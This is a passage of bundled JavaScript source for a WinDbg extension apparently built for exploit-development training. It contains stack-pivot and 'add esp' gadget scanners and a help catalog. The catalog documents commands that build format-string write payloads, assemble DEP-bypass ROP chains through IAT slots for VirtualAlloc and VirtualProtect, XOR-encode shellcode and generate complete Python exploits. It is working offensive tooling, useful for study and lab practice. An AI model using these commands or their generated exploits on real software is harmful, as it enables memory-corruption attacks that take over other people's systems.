        const maxResults = Math.min((_a = options.maxResults) != null ? _a : 50, 200);
        const executableOnly = (_b = options.executableOnly) != null ? _b : true;
        const moduleFilter = options.module;
        const chunkSize = options.mode === "thorough" ? 4096 : 16384;
        const badchars = Array.isArray(options.badchars) ? options.badchars : [];
        const warnings = [];
        const groups = /* @__PURE__ */ new Map();
        const scan8 = scanPattern({ module: moduleFilter, executableOnly, maxResults: 200, chunkSize }, Uint8Array.from([131, 196]));
        warnings.push(...scan8.warnings.map((w) => `${w.region}: ${w.message}`));
        for (const hit of scan8.hits) {
          if (badchars.length > 0 && !addressBadcharFree2(hit, badchars, pointerSize)) continue;
          const bytes = tryReadMemory(hit, 4);
          if (!bytes || bytes.length < 4 || bytes[0] !== 131 || bytes[1] !== 196 || bytes[3] !== 195) continue;
          const n = bytes[2];
          if (n === 0) continue;
          const existing = groups.get(n);
          if (existing) {
            existing.count += 1;
          } else {
            groups.set(n, { first: hit, count: 1, imm32: false });
          }
        }
        const scan32 = scanPattern({ module: moduleFilter, executableOnly, maxResults: 200, chunkSize }, Uint8Array.from([129, 196]));
        warnings.push(...scan32.warnings.map((w) => `${w.region}: ${w.message}`));
        for (const hit of scan32.hits) {
          if (badchars.length > 0 && !addressBadcharFree2(hit, badchars, pointerSize)) continue;
          const bytes = tryReadMemory(hit, 7);
          if (!bytes || bytes.length < 7 || bytes[0] !== 129 || bytes[1] !== 196 || bytes[6] !== 195) continue;
          const n = bytes[2] | bytes[3] << 8 | bytes[4] << 16 | bytes[5] << 24;
          if (n <= 0) continue;
          if (!groups.has(n)) {
            groups.set(n, { first: hit, count: 1, imm32: true });
          } else {
            groups.get(n).count += 1;
          }
        }
        const sorted = [...groups.entries()].filter(([n]) => n > 0).sort(([a], [b]) => a - b).slice(0, maxResults);
        const findings = sorted.map(([n, { first, count, imm32 }]) => ({ n, address: first, count, imm32 }));
        const rows = findings.map(({ n, address, count, imm32 }) => ({
          n: `0x${n.toString(16).toUpperCase().padStart(imm32 ? 8 : 2, "0")}`,
          decimal: n.toString(),
          enc: imm32 ? "imm32" : "imm8",
          count: count.toString(),
          address: formatAddress(address, pointerSize),
          python: `0x${address.toString(16).toUpperCase()}`
        }));
        section("ADD ESP, N ; RET Gadgets");
        if (rows.length === 0) {
          print("No add esp, N ; ret gadgets found.");
        } else {
          table(
            [
              { key: "n", header: "N (hex)", width: 10 },
              { key: "decimal", header: "N (dec)", width: 8 },
              { key: "enc", header: "Enc", width: 6 },
              { key: "count", header: "Count", width: 6 },
              { key: "address", header: "Address", width: 18 },
              { key: "python", header: "Python", width: 14 }
            ],
            rows
          );
        }
        whyItMatters("add esp, N skips N bytes of ROP chain slots \u2014 essential for aligning stdcall argument frames.");
        const stats = {
          sectionsScanned: ((_d = (_c = scan8.stats) == null ? void 0 : _c.sectionsScanned) != null ? _d : 0) + ((_f = (_e = scan32.stats) == null ? void 0 : _e.sectionsScanned) != null ? _f : 0),
          chunksRead: ((_h = (_g = scan8.stats) == null ? void 0 : _g.chunksRead) != null ? _h : 0) + ((_j = (_i = scan32.stats) == null ? void 0 : _i.chunksRead) != null ? _j : 0),
          chunksSkipped: ((_l = (_k = scan8.stats) == null ? void 0 : _k.chunksSkipped) != null ? _l : 0) + ((_n = (_m = scan32.stats) == null ? void 0 : _m.chunksSkipped) != null ? _n : 0),
          results: findings.length,
          stoppedEarly: ((_p = (_o = scan8.stats) == null ? void 0 : _o.stoppedEarly) != null ? _p : 0) + ((_r = (_q = scan32.stats) == null ? void 0 : _q.stoppedEarly) != null ? _r : 0)
        };
        return { command: "add_esp", args: options, success: true, findings, warnings, errors: [], stats };
      }
    };
    return [rop, findBytes, ropSuggest, retnGadgets, addEsp];
  }

  // src/commands/pivot.ts
  var PIVOT_PATTERNS = [
    { sequence: "xchg eax, esp ; ret", bytes: [148, 195] },
    { sequence: "xchg ecx, esp ; ret", bytes: [135, 204, 195] },
    { sequence: "xchg edx, esp ; ret", bytes: [135, 212, 195] },
    { sequence: "xchg ebx, esp ; ret", bytes: [135, 220, 195] },
    { sequence: "xchg esi, esp ; ret", bytes: [135, 244, 195] },
    { sequence: "xchg edi, esp ; ret", bytes: [135, 252, 195] },
    { sequence: "xchg ebp, esp ; ret", bytes: [135, 236, 195] },
    { sequence: "push esp ; ret", bytes: [84, 195] },
    { sequence: "mov esp, ebp ; ret", bytes: [139, 229, 195] },
    { sequence: "mov esp, eax ; ret", bytes: [137, 196, 195] },
    { sequence: "leave ; ret", bytes: [201, 195] }
  ];
  var X64_PIVOT_PATTERNS = [
    { sequence: "xchg rax, rsp ; ret", bytes: [72, 148, 195] },
    { sequence: "xchg rcx, rsp ; ret", bytes: [72, 135, 204, 195] },
    { sequence: "xchg rdx, rsp ; ret", bytes: [72, 135, 212, 195] },
    { sequence: "xchg rbx, rsp ; ret", bytes: [72, 135, 220, 195] },
    { sequence: "xchg rsi, rsp ; ret", bytes: [72, 135, 244, 195] },
    { sequence: "xchg rdi, rsp ; ret", bytes: [72, 135, 252, 195] },
    { sequence: "xchg rbp, rsp ; ret", bytes: [72, 135, 236, 195] },
    { sequence: "push rsp ; ret", bytes: [84, 195] },
    { sequence: "mov rsp, rbp ; ret", bytes: [72, 137, 236, 195] },
    { sequence: "mov rsp, rax ; ret", bytes: [72, 137, 196, 195] },
    { sequence: "leave ; ret", bytes: [201, 195] }
  ];
  function buildSequence(address, sequence) {
    const moduleInfo = findModuleByAddress(address);
    const provenance2 = {
      module: moduleInfo == null ? void 0 : moduleInfo.name,
      section: moduleInfo ? ".text" : void 0,
      // Keep the full address — x64 stack-pivot VAs exceed 32 bits. The old
      // `& 0xffffffff` truncated every x64 pivot address.
      virtualAddress: Number(address),
      fileOffset: void 0,
      executable: "EXACT",
      writable: "UNKNOWN",
      aslr: "UNKNOWN",
      rebaseable: "UNKNOWN"
    };
    const source = {
      kind: "pivot-scan",
      name: "stack-pivot",
      format: "synthetic",
      version: "v1"
    };
    return {
      schemaVersion: SEMANTIC_SCHEMA_VERSION,
      id: `pivot:${sequence}:${address.toString(16)}`,
      source,
      originalText: sequence,
      instructions: sequence.split(" ; ").map((part) => parseInstruction(part)),
      provenance: provenance2
    };
  }
  function createPivotCommand() {
    return {
      name: "pivots",
      description: "Scan for stack pivot candidates.",
      usage: "dx @$osed().pivots(module?, maxResults?, executableOnly?, mode?)",
      examples: ['dx @$osed().pivots("essfunc")', 'dx @$osed().pivots("", 50, true, "thorough")'],
      schema: {
        module: { type: "string" },
        executableOnly: { type: "boolean", default: true },
        maxResults: { type: "number", min: 1, max: 200, default: 50 },
        mode: { type: "string", enum: ["fast", "thorough"], default: "fast" }
      },
      execute(options) {
        var _a, _b, _c, _d;
        const pointerSize = getPointerSize();
        const patterns = pointerSize === 8 ? X64_PIVOT_PATTERNS : PIVOT_PATTERNS;
        const warnings = [];
        const sequenceHits = [];
        const detailsByAddress = /* @__PURE__ */ new Map();
        for (const pivot of patterns) {
          const scan = scanPattern(
            {
              module: options.module,
              executableOnly: (_a = options.executableOnly) != null ? _a : true,
              maxResults: (_b = options.maxResults) != null ? _b : 50,
              chunkSize: options.mode === "thorough" ? 4096 : 16384
            },
            Uint8Array.from(pivot.bytes)
          );
          warnings.push(...scan.warnings.map((warning) => `${warning.region}: ${warning.message}`));
          for (const hit of scan.hits) {
            const candidate = readMemory(hit, pivot.bytes.length);
            const validated = validateInstructionCandidateForPointerSize(candidate, true, true, pointerSize);
            if (!validated.flags.decoded || !validated.flags.mnemonicMatch || !validated.flags.executable) {
              continue;
            }
            detailsByAddress.set(hit, {
              sequence: pivot.sequence,
              flags: validated.flags
            });
            sequenceHits.push(buildSequence(hit, pivot.sequence));
          }
        }
        const findings = pointerSize === 8 ? [...detailsByAddress.entries()].map(([address, detail]) => ({
          address,
          sequence: detail.sequence,
          offset: `0x${address.toString(16).toUpperCase()}`,
          flags: detail.flags
        })).sort((left, right) => left.address < right.address ? -1 : 1).slice(0, Math.min((_c = options.maxResults) != null ? _c : 50, 200)) : buildCapabilityIndex(buildRopIndexFromSequences(sequenceHits, archForPointerSize(pointerSize))).query({
          capability: "STACK_PIVOT",
          executableOnly: true
        }).map((gadget) => {
          var _a2, _b2, _c2, _d2;
          const address = BigInt((_b2 = (_a2 = gadget.locations[0]) == null ? void 0 : _a2.virtualAddress) != null ? _b2 : 0);
          const detail = detailsByAddress.get(address);
          return {
            address,
            sequence: (_c2 = detail == null ? void 0 : detail.sequence) != null ? _c2 : gadget.instructions.map((instruction) => instruction.normalizedText || instruction.originalText).join(" ; "),
            offset: `0x${address.toString(16).toUpperCase()}`,
            flags: (_d2 = detail == null ? void 0 : detail.flags) != null ? _d2 : {}
          };
        }).sort((left, right) => left.address < right.address ? -1 : 1).slice(0, Math.min((_d = options.maxResults) != null ? _d : 50, 200));
        section("Stack Pivot Candidates");
        table(
          [
            { key: "address", header: "Address", width: 18 },
            { key: "sequence", header: "Sequence", width: 22 },
            { key: "python", header: "Python", width: 18 }
          ],
          findings.map((finding) => ({
            address: formatAddress(finding.address, pointerSize),
            sequence: finding.sequence,
            python: `0x${finding.address.toString(16).toUpperCase()}`
          }))
        );
        whyItMatters("Stack pivots transition execution into attacker-controlled ROP chains.");
        return {
          command: "pivots",
          args: options,
          success: true,
          findings,
          warnings,
          errors: []
        };
      }
    };
  }

  // src/core/help_catalog.ts
  function normalizeHelpExamples(examples) {
    return examples.map((example) => typeof example === "string" ? { command: example } : example);
  }
  var NAMESPACE_HELP_ENTRIES = [
    {
      name: "leak.classify",
      summary: "Classify a pointer value without dereferencing it.",
      description: "Classifies a supplied pointer value against loaded modules and memory regions. It does not inspect a pointer stored at an address and does not establish an information disclosure.",
      usage: "dx @$osed().leak.classify(value)",
      examples: ["dx @$osed().leak.classify(0x76A31240)"],
      limitations: ["Classification is debugger-observed evidence, not proof that an application exposes the value."]
    },
    {
      name: "leak.scan",
      description: "Scans an explicitly bounded range for pointer-sized values and classifies their current targets.",
      usage: "dx @$osed().leak.scan(address, length?)",
      examples: ["dx @$osed().leak.scan(0x0014DD28, 0x400)"],
      limitations: ["Reads debugger memory only; it does not establish that any pointer is externally disclosed."]
    },
    {
      name: "leak.analyze",
      description: "Extracts hexadecimal pointer candidates from supplied output text and correlates them with the current target.",
      usage: "dx @$osed().leak.analyze(text)",
      examples: ['dx @$osed().leak.analyze("Error processing request at 76A31240")'],
      limitations: ["Supplied text is leak-derived evidence, not independent proof of attacker observability."]
    },
    {
      name: "leak.base",
      description: "Calculates a candidate module base from a pointer and RVA, then validates it against the current target mapping.",
      usage: "dx @$osed().leak.base(pointer, rva)",
      examples: ["dx @$osed().leak.base(0x76A31240, 0x1240)"],
      limitations: ["A base is validated only when it matches a currently loaded module; this does not establish exploit usability."]
    },
    {
      name: "pattern.create",
      description: "Generates cyclic pattern text.",
      usage: "dx @$osed().pattern.create(length, type?)",
      examples: ['dx @$osed().pattern.create(300, "msf")']
    },
    {
      name: "pattern.offset",
      description: "Finds an offset in the selected pattern family.",
      usage: "dx @$osed().pattern.offset(value, type?)",
      examples: ['dx @$osed().pattern.offset(0x39654138, "msf")']
    },
    {
      name: "seh.visualize",
      description: "Walks the current thread SEH chain.",
      usage: "dx @$osed().seh.visualize()",
      examples: ["dx @$osed().seh.visualize()"]
    },
    {
      name: "fmt.build",
      description: "Builds a format-string write payload.",
      usage: "dx @$osed().fmt.build(addr, value, argIndex, width?, exclude?)",
      examples: ["dx @$osed().fmt.build(0x00402118, 0x625011AF, 6)"]
    },
    {
      name: "fmt.offset",
      description: "Finds the controlled format-string parameter index.",
      usage: "dx @$osed().fmt.offset(marker?, count?, firstArg?)",
      examples: ["dx @$osed().fmt.offset(0x41414141, 40)"]
    },
    {
      name: "fmt.inspect",
      description: "Inspects a paused x86 cdecl printf-family call, its format-string argument, and its format specifiers.",
      usage: "dx @$osed().fmt.inspect(family?, formatArgOffset?, max?)",
      examples: ['dx @$osed().fmt.inspect("printf")', 'dx @$osed().fmt.inspect("snprintf")'],
      limitations: ["Manual, read-only inspection only. x64 ABI argument decoding is not implemented.", "A dangerous specifier does not establish reachability or attacker control."]
    },
    {
      name: "str.read",
      description: "Reads a null-terminated ASCII or UTF-16LE string from memory.",
      usage: "dx @$osed().str.read(address, max?, encoding?)",
      examples: ["dx @$osed().str.read(0x0019F920)", 'dx @$osed().str.read(0x0019F920, 128, "utf16le")']
    },
    {
      name: "str.find",
      description: "Finds ASCII and/or UTF-16LE string bytes in loaded module sections.",
      usage: "dx @$osed().str.find(text, module?, encoding?, maxResults?)",
      examples: ['dx @$osed().str.find("VirtualProtect")', 'dx @$osed().str.find("cmd.exe", "target", "ascii", 25)']
    },
    {
      name: "str.refs",
      description: "Finds executable absolute-pointer references to a string address or literal.",
      usage: "dx @$osed().str.refs(target, module?, encoding?, maxResults?)",
      examples: ['dx @$osed().str.refs("VirtualProtect")', 'dx @$osed().str.refs(0x00403080, "target", "ascii", 25)']
    },
    {
      name: "str.bytes",
      description: "Encodes text as payload bytes and reports bad-character hits.",
      usage: "dx @$osed().str.bytes(text, encoding?, terminator?, exclude?)",
      examples: ['dx @$osed().str.bytes("cmd.exe")', 'dx @$osed().str.bytes("W00T", "ascii", true, "00 0A 0D")']
    },
    {
      name: "rop_find",
      description: "Flat alias for legacy ROP helper/module triage.",
      usage: "dx @$osed().rop_find(module?, maxResults?, executableOnly?, mode?)",
      examples: ['dx @$osed().rop_find("essfunc")']
    },
    {
      name: "rop.find",
      description: "Runs the legacy ROP helper/module triage from the ROP namespace.",
      usage: "dx @$osed().rop.find(module?, maxResults?, executableOnly?, mode?)",
      examples: ['dx @$osed().rop.find("essfunc")']
    },
    {
      name: "rop.scan",
      description: "Loads pasted RP++ output into the semantic ROP corpus. Optionally filters gadgets whose addresses contain bad characters.",
      usage: "dx @$osed().rop.scan(text, badchars?)",
      examples: [
        'dx @$osed().rop.scan("0x1000: pop eax ; ret ;")',
        'dx @$osed().rop.scan(rpOutput, "00 0A 0D")'
      ],
      seeAlso: ["rop.scan_live", "rop.capabilities", "rop.corpus.report", "rop.corpus.export"]
    },
    {
      name: "rop.scan_live",
      description: "Discovers live gadgets across one or more modules and replaces or appends to the semantic corpus.",
      usage: "dx @$osed().rop.scan_live(moduleOrModules?, badchars?, append?, maxPerPattern?, maxInstructionsPerGadget?, maxBackwardGadgets?)",
      examples: [
        'dx @$osed().rop.scan_live("compression", "00 0A 0D")',
        'dx @$osed().rop.scan_live("crypto", "00 0A 0D", true)',
        'dx @$osed().rop.scan_live("crypto", "00 0A 0D", true, 5)',
        'dx @$osed().rop.scan_live("libspp.dll", "00 0A 0D", true, 40, 6)',
        'dx @$osed().rop.scan_live("libspp.dll", "00 0A 0D", false, 40, 6, 50000)'
      ],
      seeAlso: ["rop.capabilities", "rop.corpus.export", "rop.generate"]
    },
    {
      name: "rop.corpus.lookup",
      description: "Read-only exact-address lookup in the active ROP corpus. Reports NOT_FOUND without scanning memory.",
      usage: "dx @$osed().rop.corpus.lookup(address)",
      examples: ["dx @$osed().rop.corpus.lookup(0x10154112)"],
      seeAlso: ["rop.scan_live", "rop.query", "rop.corpus.report"]
    },
    {
      name: "rop.api_plan",
      description: "Read-only Phase 1 API-resolution analysis. Finds direct IAT slots and same-image exact-export anchors, validates live pointer/module/export evidence, and reports byte constraints. It never constructs or ranks ROP chains.",
      usage: 'dx @$osed().rop.api_plan("MODULE!Symbol", badchars?)',
      examples: [
        'dx @$osed().rop.api_plan("KERNEL32!WriteProcessMemory", "00 0A 0D")',
        'dx @$osed().rop.api_plan("VirtualProtect")'
      ],
      seeAlso: ["sc.iat", "rop.slot_call", "rop.construct", "rop.prove"]
    },
    {
      name: "rop.api_build",
      description: "Bounded Phase 2 composer for API-address resolution into EAX. Revalidates Phase 1 evidence in the current stopped-debugger snapshot, then supports exact pop, mov-reg-[reg], add, and ret/ret-N gadgets. It requires an explicit continuation and never invokes the API.",
      usage: "dx @$osed().rop.api_build(target, badchars?, continuation?, preserve?, maxGadgets?, owner?, anchor?)",
      examples: ['dx @$osed().rop.api_build("KERNEL32!WriteProcessMemory", "00 0A 0D", 0x10064A0F, "", 12, "libspp.dll", "QueryDosDeviceA")'],
      seeAlso: ["rop.api_plan", "rop.construct", "rop.verify", "rop.prove"]
    },
    {
      name: "rop.query",
      description: "Filters the loaded semantic ROP corpus.",
      usage: "dx @$osed().rop.query(field, value, executableOnly?, verbose?)",
      examples: ['dx @$osed().rop.query("capability", "LOAD_REGISTER")', 'dx @$osed().rop.query("capability", "MEMORY_WRITE", false, true)'],
      details: "The default table is compact: Address, Sequence, Capability, Stack, Score. Pass true as the fourth positional argument to include module, reads/writes, memory effects, terminator, and all capabilities."
    },
    {
      name: "rop.capabilities",
      description: "Summarizes capabilities in the loaded semantic ROP corpus.",
      usage: "dx @$osed().rop.capabilities()",
      examples: ["dx @$osed().rop.capabilities()"]
    },
    {
      name: "rop.plan",
      description: "Plans feasible exploit strategies from semantic capabilities without selecting gadget addresses. Strategies: VirtualProtect, VirtualAlloc, WriteProcessMemory, VirtualProtectEx, VirtualAllocEx, WinExec, Stack Pivot.",
      usage: "dx @$osed().rop.plan(strategy, apiResolution?)",
      examples: ['dx @$osed().rop.plan("VirtualAlloc")', 'dx @$osed().rop.plan("VirtualProtect", "iat")', 'dx @$osed().rop.plan("WinExec")']
    },
    {
      name: "rop.emit",
      description: "Selects and ranks concrete gadgets for a plan strategy. Produces a gadget assignment, not an executable chain.",
      usage: "dx @$osed().rop.emit(planId, strategyId?)",
      examples: ["dx @$osed().rop.emit(1)", "dx @$osed().rop.emit(1, 3)"]
    },
    {
      name: "rop.synthesize",
      description: "Synthesizes a concrete stack layout from a plan and the current exploit state. Uses cached state from triage(); accepts optional overrides. Architecture-aware: on an x86 target it builds a stdcall frame; on an x64 target it builds a Microsoft __fastcall frame \u2014 first four integer args in RCX/RDX/R8/R9 (loaded via pop/mov gadgets), a 32-byte shadow (home) space, 16-byte stack alignment at the call, and args 5+ on the stack above the shadow space. Emits 8-byte QWORD slots and <Q-packed Python on x64.",
      usage: "dx @$osed().rop.synthesize(planId)",
      examples: [
        "dx @$osed().rop.synthesize(1)"
      ]
    },
    {
      name: "rop.construct",
      description: "Builds a badchar-safe ROP recipe that loads a value into a register using pop/arithmetic gadgets. Models each gadget's full side effects: emits filler slots for extra pops and `add esp` skips so the chain stays aligned, reports every register the recipe clobbers (including non-pop writes like `mov eax, ...`), and excludes gadgets whose ESP shift cannot be padded (push, sub esp). Pass a preserve list to exclude gadgets that would overwrite registers you need to keep live (e.g. eax already staged for a stdcall frame). Pointer-width aware: on an x64 target it builds 64-bit values (use register names like rax/rcx, values up to 0xFFFFFFFFFFFFFFFF) with width-correct two's-complement/complement/decomposition arithmetic and emits 8-byte <Q words; on x86 it stays 32-bit.",
      usage: "dx @$osed().rop.construct(register, value, badchars?, preserve?)",
      examples: [
        'dx @$osed().rop.construct("ebx", 0x201, "00 0A 0D")',
        'dx @$osed().rop.construct("ebx", 0x201, "00 0A 0D", "eax")',
        'dx @$osed().rop.construct("edx", 0x1000, "00 0A 0D", "eax ecx")'
      ]
    },
    {
      name: "rop.setup",
      description: "Packs a whole set of target registers into a clobber-safe load sequence \u2014 the tool for staging a PUSHAD or stdcall frame. Exploits multi-pop gadgets to set several registers per gadget and orders gadgets so none overwrites an already-finalized register; reports honest conflicts when no ordering works. Values must be badchar-free (build tainted values with rop.construct first). Unlike rop.construct, it reasons about all target registers at once. x86 only: multi-register packing uses sub-register parent mapping and PUSHAD/stdcall framing. On an x64 target this command declines \u2014 use rop.plan and then rop.synthesize, whose fastcall frame loads RCX/RDX/R8/R9 directly, or rop.construct for a single 64-bit register.",
      usage: 'dx @$osed().rop.setup("reg=value reg=value ...", badchars?)',
      examples: [
        'dx @$osed().rop.setup("edi=0x10001000 ebx=0x40", "00 0A 0D")',
        'dx @$osed().rop.setup("edi=0x10030000 esi=0x10040000 ebp=0x10050000 ebx=0x201 edx=0x40", "00 0A 0D")'
      ]
    },
    {
      name: "rop.frame_write",
      description: "Builds a stdcall call frame WITHOUT pushad: assembles it word-by-word in a writable buffer via a canonical `mov [eax], ecx ; ret` store (eax=pointer, ecx=value), then `xchg eax, esp` pivots ESP onto the frame so the trailing ret dispatches into the API. Null/badchar-heavy words are synthesised in ecx (preserving the eax pointer) instead of placed in the payload. Words are ordered: word0 = API address (ret enters it), word1 = post-call target (must be executable), then the stdcall args. BUF must be a writable, stable, badchar-free address.",
      usage: 'dx @$osed().rop.frame_write(buf, "word0 word1 arg1 arg2 ...", badchars?)',
      examples: [
        'dx @$osed().rop.frame_write("BUF", "VIRTUALALLOC POST_CALL 0x0 0x1000 0x3000 0x40", "00 0A 0D")',
        'dx @$osed().rop.frame_write("0x00420000", "[0x1005D060] 0x10017260 0x0 0x1000 0x3000 0x40", "00 0A 0D")'
      ]
      // A word written as [0xSLOT] dereferences that IAT slot at runtime (mov reg, [slot]) —
      // use it for an ASLR'd imported API (pass its non-ASLR IAT slot, not the resolved address).
    },
    {
      name: "rop.slot_call",
      description: "ASLR-proof stdcall call through a non-ASLR IAT slot, using a deref preamble dispatched by `jmp <reg>`. The deref/dispatch register is chosen from the loaded corpus (any register, or a two-register `mov <val>,[<ptr>]` split), ranked stable-first \u2014 not assumed to be eax. Emits, as data in a write-built frame: `pop <ptr>` (=slot), `mov <val>,[<ptr>]` (val = live API address), `jmp <val>` (dispatch), then the fake stdcall frame \u2014 arg0 = the API's return target (must be executable, e.g. shellcode / jmp esp), then the stdcall args. The API's real (ASLR'd) address is NEVER placed in the payload; it is read from the fixed IAT slot at runtime. Null/badchar args are synthesised in a register and stored (via the frame_write engine). BUF must be a writable, stable, badchar-free address. Reports honestly when the corpus has no composable deref/dispatch; warns if any preamble gadget is at a non-stable (relocating) address.",
      usage: 'dx @$osed().rop.slot_call(buf, iatSlot, "retaddr arg1 arg2 ...", badchars?, entrySkew?)',
      examples: [
        // VirtualAlloc(lpAddress, dwSize, MEM_COMMIT, PAGE_EXECUTE_READWRITE) via its IAT slot;
        // retaddr = arg1 = the shellcode address (re-commit the page RWX in place, then return into it).
        'dx @$osed().rop.slot_call("0x00420000", "0x1005D060", "SHELLCODE SHELLCODE 0x1000 0x1000 0x40", "00 0A 0D")',
        // entrySkew: if the vulnerable function returns with `ret N` (ESP is N bytes high on entry),
        // pass N so the right filler is inserted after the entry gadget. e.g. `ret 4` -> 4:
        'dx @$osed().rop.slot_call("0x00420000", "0x1005D060", "SHELLCODE SHELLCODE 0x1000 0x1000 0x40", "00 0A 0D", 4)'
      ]
    },
    {
      name: "rop.generate",
      description: 'One-command exploit generator. Discovers the IAT slot and writable buffer, builds a slot_call ROP chain for the chosen DEP-bypass API, XOR-encodes shellcode, and emits a complete Python exploit. Use api: "auto" to enumerate all candidates and select the best. All discovery is optional \u2014 pass iatSlot, buf, retAddr manually to override. Requires a loaded corpus (rop.scan / rop.scan_live).',
      usage: "dx @$osed().rop.generate(api, shellcode?, badchars?, module?, offset?)",
      examples: [
        'dx @$osed().rop.generate("auto", "", "00 0A 0D", "MSA2Mfilter03", 780)',
        'dx @$osed().rop.generate("VirtualAlloc", "FC E8 82 00 00 00 60", "00 0A 0D")',
        'dx @$osed().rop.generate("VirtualProtect")'
      ],
      seeAlso: ["rop.scan_live", "rop.verify", "rop.prove"]
    },
    {
      name: "rop.verify",
      description: "Chain verifier. Inspects a generated or manually supplied ROP chain for bad characters, unresolved placeholders, stack consumption, and register side effects. Reports static validity separately from a word-by-word runtime trace with stack-pointer movement and register state. Never modifies the chain \u2014 read-only analysis. Pointer-width aware: on an x64 target it treats each slot as an 8-byte QWORD, scans all 8 bytes for badchars, does not truncate 64-bit addresses, and traces 64-bit registers (rax..r15); on x86 it stays DWORD-based.",
      usage: "dx @$osed().rop.verify(chain?, badchars?, api?)",
      examples: [
        "dx @$osed().rop.verify()                                          // verify last rop.generate result",
        'dx @$osed().rop.verify("", "00 0A 0D")                            // verify last result with explicit badchars',
        'dx @$osed().rop.verify("10022D64 1005D060 DEADBEEF", "00 0A 0D")'
      ],
      seeAlso: ["rop.generate", "rop.prove"]
    },
    {
      name: "rop.prove",
      description: "Guided debugger-backed ROP proof. Predicts one checkpoint at a time, optionally owns one one-shot breakpoint, and never resumes execution. Reports gadget execution separately from the DEP objective.",
      usage: "dx @$osed().rop.prove(modeOrAction?, chain?, api?, checkDep?)",
      examples: [
        'dx @$osed().rop.prove("guided")',
        'dx @$osed().rop.prove("guided", "10022D64 1005D060 10027F59 100371E9", "VirtualProtect", true)',
        'dx @$osed().rop.prove("observe")',
        "dx @$osed().rop.prove()",
        'dx @$osed().rop.prove("status")',
        'dx @$osed().rop.prove("cancel")',
        'dx @$osed().rop.prove("export", "C:\\\\labs\\\\proof.json")'
      ],
      details: 'Without a chain, uses the last rop.generate result. A chain is space-separated hex words. Run rop.scan_live on its module first: the Gadgets column shows how many words were recognized, and an unrecognized gadget is treated as data. checkDep supports VirtualProtect and VirtualAlloc, and needs a chain that ends at the IAT dispatch. Use ("cancel", true) to clear breakpoints left by an earlier session.',
      seeAlso: ["rop.generate", "rop.verify"]
    },
    {
      name: "rop.build",
      description: "One-shot chain assembly with optional file output. Wraps rop.generate and writes the Python exploit to a file when a path is given. Requires a loaded corpus.",
      usage: "dx @$osed().rop.build(api, module?, badchars?, path?)",
      examples: [
        'dx @$osed().rop.build("VirtualAlloc")',
        'dx @$osed().rop.build({api: "auto", badchars: [0,0xa,0xd], path: "C:\\\\exploit.py"})'
      ],
      seeAlso: ["rop.generate", "rop.scan_live", "rop.equiv"]
    },
    {
      name: "rop.equiv",
      description: "Shows all viable value-construction recipes for loading a value into a register with the current corpus. Sorted by stack cost. Useful for manual chain building or debugging why a value can't be constructed. Pointer-width aware: on an x64 target it builds 64-bit values (rax/rcx/... , values up to 0xFFFFFFFFFFFFFFFF) and defaults the register to rax; on x86 it stays 32-bit and defaults to eax.",
      usage: "dx @$osed().rop.equiv(register, value, badchars?, preserve?)",
      examples: [
        'dx @$osed().rop.equiv("eax", 0x40, "00 0A 0D")',
        'dx @$osed().rop.equiv({register: "ecx", value: 0x1000, badchars: [0,0xa,0xd], preserve: ["ebx"]})'
      ],
      seeAlso: ["rop.construct", "rop.query", "rop.build"]
    },
    {
      name: "rop.corpus.rescan",
      description: "Re-runs scan_live on the same modules the corpus was built from. Use after relaunching the target to pick up new module bases. Keeps the same badchar set.",
      usage: "dx @$osed().rop.corpus.rescan(modules?)",
      examples: [
        "dx @$osed().rop.corpus.rescan()",
        'dx @$osed().rop.corpus.rescan("essfunc, MSA2Mfilter03")'
      ],
      seeAlso: ["rop.scan_live", "rop.corpus.validate", "rop.corpus.export"]
    },
    {
      name: "rop.export",
      description: "Exports emitted gadgets (and optionally the synthesized stack layout) as a Python exploit stub. If a file path is given, writes to disk; otherwise prints to console.",
      usage: "dx @$osed().rop.export(planId, path?)",
      examples: [
        "dx @$osed().rop.export(1)",
        'dx @$osed().rop.export(1, "C:\\\\exploit\\\\rop.py")'
      ],
      details: "Turns an emitted plan (from rop.emit) into a ready-to-paste Python exploit stub. Needs a plan id \u2014 run rop.plan then rop.emit first. This exports a single chain as Python; to save the whole gadget corpus for reuse, use rop.corpus.export instead.",
      seeAlso: ["rop.plan", "rop.emit", "rop.corpus.export"]
    },
    {
      name: "rop.corpus.export",
      description: "Exports a compact, regenerable ROP corpus and live validation fingerprint as JSON.",
      usage: "dx @$osed().rop.corpus.export(path?)",
      examples: [
        'dx @$osed().rop.corpus.export("C:\\\\notes\\\\rop-corpus.json")  // Saves the current corpus to disk.',
        "dx @$osed().rop.corpus.export()                              // print JSON to the console"
      ],
      details: "Saves the gadgets you scanned this session so you don't have to re-scan next time. Scanning a large target is slow; export once, then rop.corpus.import it in a later session. The JSON also records a fingerprint (module bases + sampled gadget bytes) so a reloaded corpus can be checked against live memory before you trust its addresses. Run this after rop.scan / rop.scan_live has populated the corpus.",
      seeAlso: ["rop.scan_live", "rop.corpus.report", "rop.corpus.import", "rop.corpus.validate"]
    },
    {
      name: "rop.corpus.report",
      summary: "Write or print a human-readable gadget inventory.",
      description: "Formats the current ROP corpus as a deterministic one-line-per-gadget report. It is for visual gadget review; rop.corpus.export remains the lossless JSON archive.",
      usage: "dx @$osed().rop.corpus.report(path?)",
      examples: [
        "dx @$osed().rop.corpus.report()",
        'dx @$osed().rop.corpus.report("C:\\\\notes\\\\rop-gadgets.txt")'
      ],
      prerequisites: ["Run rop.scan(...) or rop.scan_live(...) first. Imported corpora are marked unverified until validation."],
      limitations: ["The report performs no additional gadget scanning. Unknown module metadata and semantic facts are rendered as ?."],
      seeAlso: ["rop.scan_live", "rop.capabilities", "rop.corpus.export"]
    },
    {
      name: "rop.corpus.import",
      description: "Imports a corpus as stale evidence. Run rop.corpus.validate() before querying or planning.",
      usage: "dx @$osed().rop.corpus.import(path)",
      examples: ['dx @$osed().rop.corpus.import("C:\\\\notes\\\\rop-corpus.json")'],
      details: "Loads a corpus you previously saved with rop.corpus.export, avoiding a full re-scan. The imported corpus is INACTIVE until you run rop.corpus.validate() against the live target \u2014 gadget addresses are only trustworthy if the modules still map where they did when you exported. Querying or planning is blocked until validation succeeds.",
      seeAlso: ["rop.corpus.validate", "rop.corpus.export"]
    },
    {
      name: "rop.corpus.validate",
      description: "Validates imported module mappings and sampled gadget bytes before enabling the corpus.",
      usage: "dx @$osed().rop.corpus.validate()",
      examples: ["dx @$osed().rop.corpus.validate()"],
      details: "Activates a corpus loaded by rop.corpus.import, but only if it still matches the live target: it re-reads the recorded module bases and sampled gadget bytes and refuses if anything moved or changed (e.g. a relocated DLL). On success the corpus becomes active for query/plan/generate; on failure it reports exactly what drifted so you can re-scan instead.",
